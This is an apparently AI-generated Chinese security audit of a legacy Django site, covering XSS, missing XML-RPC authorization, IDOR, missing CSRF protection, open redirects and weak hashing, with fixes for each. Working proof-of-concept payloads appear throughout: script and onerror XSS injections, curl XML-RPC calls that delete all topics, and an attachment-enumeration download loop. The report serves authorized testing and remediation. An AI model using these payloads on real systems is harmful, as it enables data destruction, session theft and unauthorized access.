# SecAgent 安全分析报告

- 目标仓库: ``
- 提交: `unknown`
- 生成时间: 2026-12-31T00:18:00+08:00
- 模型: `` (OpenAI-compatible endpoint)
- 动态目标: `未配置（仅静态分析）`
- 分析端: 76 轮 / 停止原因 `finished`；复核端: 39 轮 / 停止原因 `finished`

> 本报告由 AI Agent 生成；发现与证据来自 Agent 分析/复核，漏洞验证 PoC 与验证效果由授权测试环境中的验证脚本/人工补充并执行。结论、证据、PoC 与复核意见仍需人类安全工程师抽查后再用于决策。

## 1. 结论摘要

- 共登记 **24** 条发现；排除复核否定后保留 **24** 条（critical 2 / high 11 / medium 11 / low 0）。
- 复核结果: ✅ 复核确认 13，⚠️ 存疑 1，— 未复核 10。
- PoC 验证状态: — 未执行 2，⚠️ 部分验证 13，✅ 已验证 9（验证方式/观察见各条目的“验证效果”；人工动态验证记录见 `poc_lab_results.json`）。

**复核人总结**

独立复核了全部 14 条发现：13 条 confirmed，1 条 uncertain（F-013）。整体质量较高，引用的行号与原文与仓库实际内容一致，未发现张冠李戴或对 Django 语义的误判（DEBUG 静态托管、模板自动转义与 |safe、Markdown safe_mode 默认 False、ORM 参数化在相关路径均未被误报）。

我亲自用只读 http_probe 复现的动态断言：/ymedia/ 目录列举（Index of /）、/nonexistent-page-xyz123/ 的 DEBUG 404 URLconf 列表、/account/password/reset/<script>/ 的 403 原样回显、/wiki/post/13/ 中 <script> 未转义输出、/account/logout/?next=http://example.com/ 的 302 Location 外跳、/xmlrpc/ 200 方法列表、/lab/time 与 /lab/uploadsf 匿名 200——均与发现描述一致。因会写库或为 POST，未执行 destructive 验证，各条 partially_verified / not_executed 的标注基本如实。

需修正/降权的点：
1) F-013（uncertain）：lib/ylinux_xmlrpc.py 缺少 `from django.conf import settings`（全文件仅 122-123 行引用 settings，我 search 确认无 import），new_media 执行到 target_path 必抛 NameError，被 handle_xmlrpc 的 bare except 吞掉，写入路径当前不可达；此外该文件第 10 行已 `from datetime import datetime`，finding 建议补该导入属 minor 错误。代码缺陷形态真实但 severity high/当前可利用性被夸大。
2) F-010：settings.DATABASES 的 ENGINE 实为 sqlite3，'PASSWORD': '123456' 未被使用，impact 中"泄露 DB 口令可直连取库"不成立；SECRET_KEY 硬编码 + session MD5 完整性校验 + pickle.loads 的核心链条成立，前置条件（需能写 session 表）已如实写明。
3) F-012：弱口令存储（单轮 SHA-1 + 5 位 random.random() 盐 + 非恒时比较）成立，但 CVSS 7.4/high 偏高（需先获得哈希方可离线破解）。
4) F-002/F-003 的 exploit 叙述中夹带的旁证（csrf 未启用、SECRET_KEY 可伪造 cookie）分别以 F-005/F-010 的成立为前提，不影响各自根因。

**分析 Agent 工作总结**

对 ylinux_old-master（Python 2 / Django 1.x 风格站点）完成白盒审计，共提交 14 条发现（F-001 ~ F-014），其中 6 条经 http_probe 动态验证（verified）：\n\n**misconfiguration** F-001 settings.py DEBUG=True + urls.py static.serve(show_indexes=True) → 调试 404 泄露完整 URLconf，/ymedia/ 与 /ymedia/ydata/topics/ 可目录列举（实测 200 Index of /）。\n**xss** F-003 account/password/reset/<key> 反射型 XSS（实测 403 响应原样输出 <script>alert(1)</script>）；F-006 Post.body_html 存储型 XSS（实测 /wiki/post/13/ 原样输出 <script>）；F-011 Topic.body_html 存储型 XSS（wiki/topic.html + bbs/topic.html 的 |safe，上游 Topic.save_file 的 Markdown 未开 safe_mode）；F-014 /lab/uploadsf 匿名上传文件名未转义拼入 HTML/JS 响应。\n**access_control** F-002 wiki/editPostAJAX 缺所有权校验（IDOR，同文件 edit_topic/manage_topic/del_post 都有该检查）；F-004 XML-RPC 仅校凭据不校权限（delete_all_topic 任意用户可清空全站、edit_topic 可改他人主题）；F-008 download_attachment 无认证/授权，匿名可遍历 ID 下载任意附件；F-009 /lab/update_post_profile 无认证触发全表 Post 写入。\n**csrf** F-005 MIDDLEWARE_CLASSES 未含 CsrfViewMiddleware，全仓库仅一处 {% csrf_token %}，所有写操作可跨站伪造（且多数接受 GET）。\n**open_redirect** F-007 /account/logout/?next=http://example.com/ 实测 302 Location 可控（login 的 next 同类问题）。\n**crypto** F-012 自定义口令存储单轮 sha1 + 5 位 PRNG 盐。\n**file_handling** F-013 XML-RPC metaWeblog.newMediaObject 任意文件上传至 MEDIA 静态目录。\n**misconfiguration** F-010 硬编码 SECRET_KEY / 数据库口令，且 SECRET_KEY 是自定义 session MD5 防篡改 + pickle.loads 的唯一密钥。\n\n共性根因：自建认证/会话体系绕开了 Django 的安全中间件（无 CSRF、无 ALLOWED_HOSTS、自写 signed-session 用 MD5+pickle），内容渲染链统一依赖未启 safe_mode 的 Markdown + 模板 |safe，权限模型只在少数视图手工实现且不一致（IDOR、XML-RPC 无授权）。

## 2. 发现总览

| ID | 标题 | 类别 | CWE | 严重性 | 置信度 | 复核 | PoC验证 | 位置 |
|---|---|---|---|---|---|---|---|---|
| F-016 | 主题与回复正文未经 HTML 净化即经 \|safe 输出，导致存储型 XSS | xss | CWE-79 | critical | high | — 未复核 | ✅ 已验证 | app/ydata/models.py:198 |
| F-019 | XML-RPC has_auth 不检查权限，任意有效账号可调用 delete_all_topic/delete_topic 删除全站主题 | access_control | CWE-862 | critical | high | — 未复核 | ⚠️ 部分验证 | lib/ylinux_xmlrpc.py:39 |
| F-004 | XML-RPC 接口仅校凭证不校权限：任意登录用户可删除全部主题或编辑他人主题 | access_control | CWE-862 | high | high | ✅ 复核确认 | ⚠️ 部分验证 | lib/ylinux_xmlrpc.py:60 |
| F-008 | ydata/download_attachment 无认证与授权检查：匿名可遍历 ID 下载全站任意附件 | access_control | CWE-306 | high | high | ✅ 复核确认 | ⚠️ 部分验证 | app/ydata/views.py:117 |
| F-009 | /lab/update_post_profile 无认证保护：匿名请求触发全表 Post 遍历写入 | access_control | CWE-306 | high | high | ✅ 复核确认 | ⚠️ 部分验证 | app/ylab/views.py:37 |
| F-012 | 自定义口令存储使用单轮 sha1 + 5 位弱盐（PRNG 生成），口令哈希易被离线破解 | crypto | CWE-916 | high | high | ✅ 复核确认 | — 未执行 | app/account/models.py:228 |
| F-013 | XML-RPC metaWeblog.newMediaObject 任意文件上传：文件名/类型未限制，写入 MEDIA 静态目录可致存储型 XSS | file_handling | CWE-22 | high | high | ⚠️ 存疑 | ⚠️ 部分验证 | lib/ylinux_xmlrpc.py:113 |
| F-018 | 附件上传未做扩展名/类型白名单，文件名直接拼入路径，落盘到静态目录形成同源 XSS | file_handling | CWE-434 | high | medium | — 未复核 | ⚠️ 部分验证 | app/ydata/views.py:78 |
| F-020 | DEBUG=True 下 /ymedia/ 以 show_indexes=True 挂载，匿名可列举并下载全站主题正文与附件 | misconfiguration | CWE-548 | high | high | — 未复核 | ✅ 已验证 | urls.py:59 |
| F-021 | 密码重置密钥永久有效且使用后不作废，旧链接可反复用于接管账号 | access_control | CWE-285 | high | high | — 未复核 | ⚠️ 部分验证 | app/account/views.py:217 |
| F-022 | 目录级 ACL 只保护写路径：私有目录（groups 白名单）下的主题与回复可被匿名按 id 遍历读取 | access_control | CWE-862 | high | high | — 未复核 | ⚠️ 部分验证 | app/ydata/models.py:91 |
| F-023 | 匿名可用的 /contact/ 表单把用户提供的 sender 作为发件人并自动加发，可被用作邮件伪造/垃圾邮件跳板 | misconfiguration | CWE-16 | high | medium | — 未复核 | ⚠️ 部分验证 | app/home/views.py:34 |
| F-024 | 缺失 URL name 导致 500 + DEBUG 技术错误页向匿名用户泄露堆栈与配置（含 SECRET_KEY） | misconfiguration | CWE-200 | high | high | — 未复核 | ✅ 已验证 | app/me/views.py:23 |
| F-001 | 生产配置 DEBUG=True 且启用 static.serve 目录列举，泄露 URLconf/配置与附件目录结构 | misconfiguration | CWE-489 | medium | high | ✅ 复核确认 | ✅ 已验证 | settings.py:18 |
| F-002 | wiki/editPostAJAX 缺少所有权校验，任意登录用户可编辑他人帖子（IDOR） | access_control | CWE-639 | medium | high | ✅ 复核确认 | ⚠️ 部分验证 | app/wiki/views.py:447 |
| F-003 | account/password/reset/<key> 反射型 XSS（key 未转义拼入 HttpResponseForbidden） | xss | CWE-79 | medium | high | ✅ 复核确认 | ✅ 已验证 | app/account/views.py:202 |
| F-005 | 全局缺失 CSRF 防护（MIDDLEWARE_CLASSES 无 CsrfViewMiddleware），写操作可被跨站请求伪造 | csrf | CWE-352 | medium | high | ✅ 复核确认 | ⚠️ 部分验证 | settings.py:98 |
| F-006 | 存储型 XSS：Wiki 回复正文经 Markdown 未开启 safe_mode 后以 \|safe 渲染（post.body_html） | xss | CWE-79 | medium | high | ✅ 复核确认 | ✅ 已验证 | templates/wiki/post.html:12 |
| F-007 | account/logout 的 next 参数未校验导致开放重定向（可作钓鱼跳板） | open_redirect | CWE-601 | medium | high | ✅ 复核确认 | ✅ 已验证 | app/account/views.py:55 |
| F-010 | settings.py 硬编码 SECRET_KEY 与数据库口令，且同一密钥用于会话 MD5 防篡改校验 + pickle 反序列化 | misconfiguration | CWE-798 | medium | medium | ✅ 复核确认 | — 未执行 | settings.py:79 |
| F-011 | 存储型 XSS：主题正文 body_html 未经净化即以 \|safe 输出（wiki/topic.html、bbs/topic.html） | xss | CWE-79 | medium | high | ✅ 复核确认 | ⚠️ 部分验证 | templates/wiki/topic.html:53 |
| F-014 | /lab/uploadsf 匿名可访问且上传文件名未转义拼入 HTML/JS 响应，反射型 XSS | xss | CWE-79 | medium | medium | ✅ 复核确认 | ⚠️ 部分验证 | app/ylab/views.py:31 |
| F-015 | 注册/重置密码视图将 URL 路径中的 key 未转义回显，导致反射型 XSS | xss | CWE-79 | medium | high | — 未复核 | ✅ 已验证 | app/account/views.py:102 |
| F-017 | logout/login 的 next 参数未做白名单校验，导致开放重定向 | open_redirect | CWE-601 | medium | high | — 未复核 | ✅ 已验证 | app/account/views.py:54 |

## 3. 详细发现

### F-016 · 主题与回复正文未经 HTML 净化即经 |safe 输出，导致存储型 XSS `[critical]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需要一个已登录的普通用户账号（能向无组限制 Catalog 发帖）。无需管理员权限。

**问题描述**

内容渲染链路完全缺失 HTML 净化：仓库自带的 markdown 2.0.3 在 lib/markdown/__init__.py:188 默认 safe_mode=False，而 app/ydata/models.py:198（Topic.save_file 的 convertFile）与 :260（Post.save 的 markup='none' 分支）均未传 safe_mode，正文中的原始 HTML 块被原样写入 <id>.html；模板又以 `|safe` 输出（templates/wiki/topic.html:54、:59，templates/wiki/post.html:12，templates/wiki/replayAJAX.html:16，templates/wiki/editPostAJAX.html:19，templates/bbs/topic.html:23、:30，app/wiki/utils.py:18 共 8 处）。两个 Post 创建点（app/ydata/forms.py:46、app/wiki/views.py:435）硬编码 markup='none'，使模型中唯一带 safe_mode='escape' 的分支（:256）在业务上永远不可达。ylinux_text_filter 作为 myfilter 还会在净化前就把未转义的 Attachment.name/Topic.name 拼进 HTML（:408,426,444）。

- **输入来源 (source)**: 主题正文（AddTopicForm.text，app/ydata/forms.py:71）、回复正文（app/wiki/views.py:432 的 request.POST.get('body')）
- **危险点 (sink)**: app/ydata/models.py:198（Topic.save_file）与 :260（Post.save、markup='none'）生成的 body_html，经 templates/wiki/topic.html:54、templates/wiki/post.html:12、app/wiki/utils.py:18 等 8 处 |safe 输出
- **影响 (impact)**: 普通用户可持久植入任意脚本，在他人（含管理员）浏览主题或回复页时执行，窃取会话、伪造发帖、借助后台无 CSRF 防护执行管理操作（如删除、群发邮件）；配合 /ymedia/ 静态目录直接将渲染后的 .html 作为 text/html 提供，脚本还可通过直链触发。
- **修复建议**: 1) 给两处 Markdown 调用显式传 safe_mode：`Markdown(extensions=['fenced_code'], safe_mode='escape')`（app/ydata/models.py:198 与 :260）。2) 删除模板中 8 处 body_html|safe（topic.html:54,59、post.html:12、replayAJAX.html:16、editPostAJAX.html:19、bbs/topic.html:23,30、wiki/utils.py:18），改由后端输出净化后的 HTML。3) ylinux_text_filter（:408,426,444）拼接 Attachment.name/Topic.name 时用 django.utils.html.escape。4) 另加 Content-Security-Policy 响应头作为纵深防御。

**代码证据**

`app/ydata/models.py:198`

```python
        Markdown(extensions=['fenced_code']).convertFile(input=self.body_path, 
                       output=self.body_html_path, 
                       encoding="utf8", myfilter=ylinux_text_filter)
```

`lib/markdown/__init__.py:188`

```python
                 safe_mode = False,
```

`app/ydata/models.py:260`

```python
            self.body_html = Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(self.body))
```

`templates/wiki/topic.html:54`

```python
    {{ topic.body_html|safe }}
```

`templates/wiki/post.html:12`

```python
    <p>{{ post.body_html|safe }}</p>
```

**漏洞验证 PoC**

前置条件：一个已登录的普通账号；存在 groups 为空（默认 fail-open）的 Catalog。

1. 登录后向主题添加接口提交正文：
```
POST /wiki/catalog/<catalog_id>/addtopic/
name=proof&text=<script>document.title='POC'</script>&markup=markdown&catalog=<catalog_id>
```
服务端 Topic.save_file 调用 `Markdown(extensions=['fenced_code']).convertFile(...)`（未传 safe_mode）→ 写入 ymedia/ydata/topics/<id>.html 时原样保留 script。
2. 访问 `/wiki/topic/<新id>/`（模板 templates/wiki/topic.html:54 用 `|safe`）或直接访问 `/ymedia/ydata/topics/<id>.html`，浏览器即执行脚本。
3. 回复路径同样可注入：
```
POST /wiki/topic/<topicID>/replayAJAX/
body=<img src=x onerror=alert(document.cookie)>
```
replayAJAX 硬编码 markup='none'（app/wiki/views.py:435）→ Post.save 的 `Markdown(...).convert(ylinux_text_filter(body))`（:260）无 safe_mode → templates/wiki/post.html:12 `|safe` 输出。

实际观察（只读）：GET /ymedia/ydata/topics/1.html 返回的全文为 `<script>document.title='TOPICXSS'</script>`，已存在录入的原始 script 未被转义。

**验证效果**（✅ 已验证，方法: 同源只读 GET 探测存储后的渲染产物 + 代码链路审查）

GET /ymedia/ydata/topics/1.html 返回 200，content-type: text/html，响应体全文为 `<script>document.title='TOPICXSS'</script>`，无任何转义；GET /ymedia/ydata/topics/1.src 返回 200，正文同样为原始 script。证明 Topic.save_file 的 Markdown 渲染未对原始 HTML 净化，且 /ymedia/ 静态目录直接以 text/html 提供该渲染产物。

![【非浏览器截图】本次会话无浏览器截图工具，此处为 http_probe 对同源站点只读 GET /ymedia/ydata/topics/1.html 的原始响应体记录（200, content-type: text/html, 全文 `<script>document.title='TOPICXSS'</script>`），可直接证明未净化。](http_probe 响应记录：GET /ymedia/ydata/topics/1.html -> 200 text/html，body 为原始 <script> 标签)

验证记录: `http_probe 响应记录：GET /ymedia/ydata/topics/1.html（200, text/html）与 GET /ymedia/ydata/topics/1.src（200）`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-019 · XML-RPC has_auth 不检查权限，任意有效账号可调用 delete_all_topic/delete_topic 删除全站主题 `[critical]`

- 类别: `access_control` · CWE: `CWE-862` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 任意有效账号（has_auth 仅调 authenticate()，不检查 is_active / has_perm）；/xmlrpc/ 无需任何权限。

**问题描述**

XML-RPC 认证函数 has_auth（lib/ylinux_xmlrpc.py:39-45）仅调用自研 authenticate() 判断用户是否存在，不检查 is_active、is_staff、更不检查 has_perm；而 settings.py:165-166 注册的 delete_topic（:47）不校验 topic.user 归属，delete_all_topic（:60）甚至无任何二次授权，任何存在账号一条 XML-RPC 调用即可删除全站所有主题。

- **输入来源 (source)**: XML-RPC 请求参数 user / passwd / id
- **危险点 (sink)**: lib/ylinux_xmlrpc.py:60-69（delete_all_topic 无权限校验）与 :47-58（delete_topic 不校验 topic.user）
- **影响 (impact)**: 任意一个已注册的普通账号（甚至未激活账号，因 has_auth 不检查 is_active）通过 XML-RPC 可一条请求删除全站所有主题与回复（delete_all_topic）；该端点同时位于 @csrf_exempt 的 /xmlrpc/ 下（lib/django_xmlrpc/views.py:73）。delete_topic 也不校验 topic.user 归属，可删任意主题。
- **修复建议**: 1) has_auth 之后必须附加授权校验：delete_all_topic 要求 is_superuser 或专门权限；delete_topic 要求 topic.user == user 或相应权限。2) 检查 user.is_active。3) 从 XMLRPC_METHODS 中移除 delete_all_topic，或要求二次带外确认。4) 关闭 XMLRPC_DEBUG，并审计 settings.py:164-175 注册的全部 8 个方法是否做归属校验。

**代码证据**

`lib/ylinux_xmlrpc.py:39`

```python
def has_auth(user, passwd):

    user = authenticate(username=user, password=passwd)
    if user is not None:
        return True
    else:
        return False
```

`lib/ylinux_xmlrpc.py:60`

```python
def delete_all_topic(user, passwd):
    '''delete all topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        Topic.objects.all().delete()
        return True
```

`lib/ylinux_xmlrpc.py:47`

```python
def delete_topic(id, user, passwd):
    '''delete one topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        topic = Topic.objects.get(pk=id)
```

`settings.py:165`

```python
    ('ylinux_xmlrpc.delete_topic', 'delete_topic'),
    ('ylinux_xmlrpc.delete_all_topic', 'delete_all_topic'),
```

**动态观察**

GET /xmlrpc/ -> 200，页面输出 XML-RPC Service（未认证可达）

**漏洞验证 PoC**

前置条件：任意有效账号（不需要 is_active、不需要任何权限）。

1. 匿名读取方法列表确认端点在线：
```
GET /xmlrpc/ HTTP/1.1
```
2. 调用删除所有主题（破坏型，仅作说明，勿在真实环境执行）：
```
POST /xmlrpc/ HTTP/1.1
Content-Type: text/xml

<?xml version="1.0"?>
<methodCall>
  <methodName>delete_all_topic</methodName>
  <params>
    <param><value><string>user01</string></value></param>
    <param><value><string>password01</string></value></param>
  </params>
</methodCall>
```
预期响应：`<boolean>1</boolean>`，同时全站 Topic 被删除。

3. 非破坏的最小证明：用 metaWeblog.getRecentPosts 拿到全站主题（含 hidden/recycled）。

**验证效果**（⚠️ 部分验证，方法: 同源只读 GET 探测（http_probe）+ 代码审查）

GET /xmlrpc/ 返回 200，content-type: text/html; charset=utf-8，页面输出 “XML-RPC Service” 及完整头尾模板，证明端点已上线且未认证可达。未执行 XML-RPC 写调用（delete_all_topic 会删全站数据），授权缺陷由代码审查确认：has_auth 内无任何 is_active / has_perm 判定，delete_all_topic 直接 Topic.objects.all().delete()。

![【非浏览器截图】本次会话无浏览器截图工具，且不允许发写请求；此处为 http_probe 对 /xmlrpc/ 的只读响应（HTTP 200，“XML-RPC Service”），表明端点对匿名开放；写方法未实际调用以免删库。](http_probe 响应记录：GET /xmlrpc/ -> 200，页面为 “XML-RPC Service”)

验证记录: `http_probe：GET /xmlrpc/ -> 200（页面标题 “XML-RPC Service”）；代码：lib/ylinux_xmlrpc.py:39-69`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-004 · XML-RPC 接口仅校凭证不校权限：任意登录用户可删除全部主题或编辑他人主题 `[high]`

- 类别: `access_control` · CWE: `CWE-862` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 需要一个有效账号口令（任意普通注册用户）；无需管理员权限；XML-RPC 端点 /xmlrpc/ 对公网开放且 URLconf 无 IP 限制

**问题描述**

根因：/xmlrpc/ 端点（urls.py:47）向公网注册了一批写方法，但 lib/ylinux_xmlrpc.py 中的授权逻辑仅依靠 has_auth(user, passwd) 验证“凭据对不对”，完全没有“能不能做”的权限/所有权校验（没有 has_perm、没有 topic.user == 调用者、甚至 delete_all_topic 这种全站清空操作也只需任意用户）。因此任何自注册的普通账号都可调用 delete_all_topic 一键清空全站主题，或调 delete_topic/edit_topic 操作任意他人的主题，同时绕过 Web 层已有的 catalog.has_access() 与 topic.closed 检查。

- **输入来源 (source)**: XML-RPC 请求参数 user/passwd/id/struct（POST 体）
- **危险点 (sink)**: lib/ylinux_xmlrpc.py:49、62、170 — 这些方法仅调用 has_auth(user, passwd) 验证凭据存在，未检查调用者是否为 topic 所有者/是否具备管理员权限，就执行 Topic.objects.all().delete() / topic.delete() / topic.save()
- **影响 (impact)**: 任意已注册的普通用户（甚至刚通过邮箱注册流程自建账号的人）可：
1) 调用 delete_all_topic 无限制地删除全站所有主题（可用性彻底破坏，不可逆）；
2) 调用 delete_topic 删除任意他人主题；
3) 调用 edit_topic 修改任意他人主题的标题和正文（含植入存储型 XSS）；
4) 绕过 Web 层对 Catalog 用户组（has_access）和 topic.closed 锁帖的检查。
- **修复建议**: 1) 对所有 xmlrpc 写方法（delete_topic / delete_all_topic / edit_topic / new_topic）除了 has_auth 还必须做授权：
```python
u = authenticate(username=user, password=passwd)
if not u or not u.has_perm('ydata.delete_topic'):  # 或 u.is_superuser
    raise Fault(-1, 'Permission denied')
```
对 delete_topic / edit_topic 还要校验 `topic.user_id == u.id or u.has_perm(...)`；
2) delete_all_topic 这种危险方法应删除或仅允许超级用户，并移除 settings.XMLRPC_METHODS 中的注册；
3) edit_topic 也要像 Web 层一样校验 catalog.has_access(user) 与 topic.closed；
4) 关闭 XMLRPC_DEBUG；生产环境如不用 XML-RPC 建议直接下线 /xmlrpc/；
5) 修复 lib/ylinux_xmlrpc.py 缺失的 `from django.conf import settings`（new_media 目前会 NameError）。

**代码证据**

`lib/ylinux_xmlrpc.py:60`

```python
def delete_all_topic(user, passwd):
    '''delete all topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        Topic.objects.all().delete()
        return True
```

`lib/ylinux_xmlrpc.py:47`

```python
def delete_topic(id, user, passwd):
    '''delete one topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        topic = Topic.objects.get(pk=id)
        topic.posts.all().delete()
        topic.delete()
        return True
    except:
        raise Fault(-1, "delete one topic failed")
```

`settings.py:164`

```python
XMLRPC_METHODS = (
    ('ylinux_xmlrpc.delete_topic', 'delete_topic'),
    ('ylinux_xmlrpc.delete_all_topic', 'delete_all_topic'),

    # MetaWebBlog API
    ('ylinux_xmlrpc.new_topic', 'metaWeblog.newPost'),
    ('ylinux_xmlrpc.new_media', 'metaWeblog.newMediaObject'),
    ('ylinux_xmlrpc.edit_topic', 'metaWeblog.editPost'),
```

**漏洞验证 PoC**

前置：任何拥有有效账号口令的普通用户（如通过 /account/register/ 申请流程自建的账号），记作 <USER>/<PASSWORD>。

1) 确认端点存在（只读，已实测）：
```bash
curl -s http://192.168.229.128:8001/xmlrpc/
# 返回 200，页面列出已注册的 xmlrpc 方法（含 delete_topic / delete_all_topic）
```

2) 以普通用户凭据调用删除单个主题（破坏性，仅作演示；请用测试站）：
```bash
curl -s -X POST http://192.168.229.128:8001/xmlrpc/ -H 'Content-Type: text/xml' --data-binary '
<?xml version="1.0"?>
<methodCall>
  <methodName>delete_topic</methodName>
  <params>
    <param><value><int>1</int></value></param>
    <param><value><string><USER></string></value></param>
    <param><value><string><PASSWORD></string></value></param>
  </params>
</methodCall>'
```
预期：返回 `<boolean>1</boolean>`，且 `GET /wiki/topic/1/` 变为重定向到 topic_not_exist（证明已被删）。

3) 更恶列：把方法名换成 delete_all_topic 并只传两个参数，则全站主题被清空：
```xml
<methodName>delete_all_topic</methodName>
<params><param><value><string><USER></string></value></param>
<param><value><string><PASSWORD></string></value></param></params>
```
预期：返回 `<boolean>1</boolean>`，全站 wiki/bbs 主题消失。（不可逆，生产环境切勿执行；本报告未实际执行。）

4) 修改他人主题：`edit_topic` 传 postid=1 + 任意用户凭据即可将 topic.name 改为任意值。

**验证效果**（⚠️ 部分验证，方法: code_review + http_probe（只读））

GET /xmlrpc/ 返回 200，content-type text/html，页面正文包含 “XML-RPC Service”（django_xmlrpc 的方法列表模板），确认端点公网可达且未受认证保护。代码层面：lib/ylinux_xmlrpc.py:39-45 has_auth 仅调 authenticate()，:47-58 delete_topic 与 :60-69 delete_all_topic 在 has_auth 之后直接删除；settings.py:164-174 已将两者注册到 xmlrpcdispatcher。未实际发送 XML-RPC POST（写入/删除型操作，破坏性）因此未做动态验证。

![GET /xmlrpc/ 返回 200 并公开列出已注册的 XML-RPC 方法](report-assets/xmlrpc-endpoint-methods.png)

验证记录: `http_probe 日志（GET /xmlrpc/）`

**复核意见**（✅ 复核确认）: 代码核实 lib/ylinux_xmlrpc.py：has_auth(39-45) 仅调 authenticate() 判断凭据是否正确；delete_topic(47-58) 与 delete_all_topic(60-69) 在其后直接 Topic.objects.get(pk=id).delete() / Topic.objects.all().delete()，无任何所有权或 has_perm/is_superuser 判断；edit_topic(168-185) 同样只查凭据即改 topic.name 并 save_file，完全绕过 Web 层 edit_topic 视图的 `topic.user != request.user` 校验和 catalog.has_access / topic.closed 检查。settings.py:164-174 确实把 delete_topic、delete_all_topic、edit_topic 等注册到 XMLRPC_METHODS。我 http_probe 复核 GET /xmlrpc/ 返回 200 且为 "XML-RPC Service" 页面，端点公网可达、无 IP 限制。破坏性操作未动态执行，partially_verified 标注准确。severity high 与"任意普通用户可清空全站主题"的影响相称。

---

### F-008 · ydata/download_attachment 无认证与授权检查：匿名可遍历 ID 下载全站任意附件 `[high]`

- 类别: `access_control` · CWE: `CWE-306` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 无（匿名即可）；只需知道/枚举 Attachment 的 id

**问题描述**

根因：ydata.views 中 download_attachment 未加 @login_required，也没有任何对象级授权（未校验 a.user 或所属 topic 的 catalog.has_access），任意匿名用户只要知道 Attachment.id 即可读取服务器上任意用户上传的文件；邻旁的 remove_attachment 却加了 @login_required，说明是遗漏而非常规设计。此外该视图还在 GET 中 a.save() 修改数据库（dtimes 计数），违反只读语义。

- **输入来源 (source)**: URL 路径参数 id（ydata/urls.py:9 的 `(?P<id>\d+)`）
- **危险点 (sink)**: app/ydata/views.py:117-126 — download_attachment 无任何认证/授权检查，直接 get_object_or_404(Attachment, pk=id) 并 open(a.get_absolute_path()).read() 写回响应
- **影响 (impact)**: 任意匿名访问者可通过递增 id 批量下载全站所有用户上传的附件（包括声明为仅目录/用户组可见的私有资料），并可通过响应头 Content-Disposition 拿到原始文件名；同时每次下载都会修改数据库（dtimes+1），可被用来刷流量/修改计数。
- **修复建议**: 1) 为 download_attachment 加 @login_required；
2) 增加授权检查：附件所有者/所属 topic 的 catalog.has_access(request.user) 为真才允许下载：
```python
if not (request.user.has_perm('ydata.view_attachment') or a.user == request.user
        or (a.topic and a.topic.catalog.has_access(request.user))):
    return HttpResponseForbidden()
```
3) 避免用可猜的连续主键作为唯一下载凭据（可引入随机 token）；
4) 将下载计数递增改为异步/非写入式统计，避免 GET 请求修改数据。

**代码证据**

`app/ydata/views.py:117`

```python
def download_attachment(request, id):

    a = get_object_or_404(Attachment,pk=id)

    a.dtimes += 1
    a.save()

    print a.get_absolute_path()
    f = open(a.get_absolute_path())
    response = HttpResponse(f.read())
```

`app/ydata/urls.py:9`

```python
    url(r'^attachment/(?P<id>\d+)/download/$', 'download_attachment', name='download_attachment'),
```

`app/ydata/views.py:109`

```python
@login_required
```

**漏洞验证 PoC**

前置：无（匿名）。
```bash
# 1) 先通过目录列举（F-001）拿到真实文件名：
curl -s 'http://192.168.229.128:8001/ymedia/ydata/topics/' | grep href

# 2) 遍历附件 ID 直接下载：
for i in $(seq 1 50); do
  curl -s -o att_$i.bin -D - "http://192.168.229.128:8001/ydata/attachment/$i/download/" | head -5
done
```
预期：返回 200，Content-Type 为 mime 类型，Content-Disposition: attachment; filename=...，响应体为文件内容；不存在的 ID 返回 404。无需任何登录/权限。

**验证效果**（⚠️ 部分验证，方法: code_review + http_probe（尝试））

代码：app/ydata/views.py:117 的 download_attachment 上方无任何认证装饰器（对比 :109 remove_attachment 有 @login_required）；:119 get_object_or_404 后直接打开文件返回。尝试用 http_probe GET /ydata/attachment/1/download/ 时被工具的状态变更保护规则拒绝（因为该 GET 内部会执行 a.save() 修改全局数据），故未完成动态验证。

**复核意见**（✅ 复核确认）: 代码核实 app/ydata/views.py：117 行 `def download_attachment(request, id):` 上方没有任何装饰器（109 行的 @login_required 属于紧邻的 remove_attachment 111-114），函数体直接 get_object_or_404(Attachment,pk=id) 后 a.dtimes+=1; a.save(); open(a.get_absolute_path()).read() 写入响应，无 a.user / topic.catalog.has_access 等任何对象级授权；app/ydata/urls.py:9 将其挂载到 /ydata/attachment/(?P<id>\d+)/download/，urls.py:30 公开 include。对比同文件 upload_single_file(31) 与 remove_attachment(109) 均有 @login_required，确属遗漏而非设计。我想用 http_probe 以不存在的 id 探测被工具的状态变更保护规则拒绝（该 GET 会写库），因此未动态验证，finding 的 partially_verified 标注如实。附带同意 finding 指出的 GET 修改数据库的语义问题；另外 MEDIA_ROOT 下的附件在 F-001 的 show_indexes 下也可直接列举下载，但这不削弱本条缺少授权的结论。severity high 与"匿名遍历 id 下载全站附件"相称。

---

### F-009 · /lab/update_post_profile 无认证保护：匿名请求触发全表 Post 遍历写入 `[high]`

- 类别: `access_control` · CWE: `CWE-306` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 无：匿名 HTTP GET 即可（/lab/ 路由在 urls.py:31 公开挂载）

**问题描述**

根因：app/ylab/views.py 里的三个调试/维护视图（time、upload_single_file、update_post_profile）完全没有 @login_required 或 @permission_required，且 urls.py:6-8 把 /lab/ 路由公开挂载。其中 update_post_profile 会遍历全库 Post 并逐个 save()（重写 touser、updated 字段），属未授权状态变更；同文件的 upload_single_file 也是匿名可调用。

- **输入来源 (source)**: 匿名 HTTP 请求（无需参数）
- **危险点 (sink)**: app/ylab/views.py:37-46 — update_post_profile 无认证/权限校验，直接对 Post.objects.all() 逐条 p.save()
- **影响 (impact)**: 任意匿名访问者可反复触发全库 Posts 遍历写入：重置所有帖子的 updated 时间戳（影响排序、RSS、首页最新回复），重写 touser 字段，并在大表时造成显著数据库/CPU 负载（可被用于 DoS）。
- **修复建议**: 1) 删除或下线 /lab/ 下的调试/维护端点（ylab/views.py 三个视图均为开发期遗留）；
2) 如必须保留，至少加 @permission_required('ydata.edit_topic') 或仅允许 superuser，并改为只接受 POST + CSRF；
